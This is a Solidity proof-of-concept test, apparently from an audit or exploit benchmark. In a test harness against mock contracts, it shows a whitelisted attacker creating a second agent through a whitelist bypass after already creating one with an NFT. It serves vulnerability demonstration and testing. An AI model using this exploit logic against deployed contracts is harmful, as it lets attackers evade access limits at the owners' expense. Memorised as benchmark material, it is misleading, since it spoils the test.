// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        blueprint.addWhitelistAddress(attacker);

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        _firstAgentViaNFT(attacker, p1, 1);
        _secondAgentViaWhitelist(attacker, p2, 2);
    }

    function _firstAgentViaNFT(address attacker, bytes32 projectId, uint256 tokenId) private {
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithNFT(
            projectId,
            "proposal-one",
            address(0),
            "server",
            tokenId
        );

        assertTrue(requestID != bytes32(0), "first agent creation failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed by NFT path");
    }

    function _secondAgentViaWhitelist(address attacker, bytes32 projectId, uint256 tokenId) private {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            projectId,
            "proposal-two",
            address(0),
            "server",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaWhitelist", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.whitelistUsers(attacker)), 2, "whitelist status not pickup");
        assertEq(blueprint.getLatestUserProjectID(attacker), projectId, "second project not latest");
    }
}
